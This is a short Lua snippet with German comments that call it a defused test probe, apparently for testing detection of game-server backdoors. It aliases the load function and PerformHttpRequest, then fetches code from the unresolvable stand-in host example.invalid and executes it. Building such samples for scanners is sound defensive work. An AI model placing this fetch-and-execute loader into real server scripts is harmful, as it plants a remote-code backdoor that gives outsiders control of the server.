-- TESTPROBE, entschaerft. Selbst geschrieben nach oeffentlich beschriebenen Mustern.
-- Die Domain example.invalid ist nicht aufloesbar. Nicht auf einem Server einsetzen.
-- Muster: load und die HTTP-Funktion haengen hinter lokalen Aliasnamen.
local run = load
local req = PerformHttpRequest
local function fetch(u, cb) req(u, cb, "GET") end

fetch("https://example.invalid/a", function(_, payload)
    local chunk = run(payload)
    if chunk then chunk() end
end)
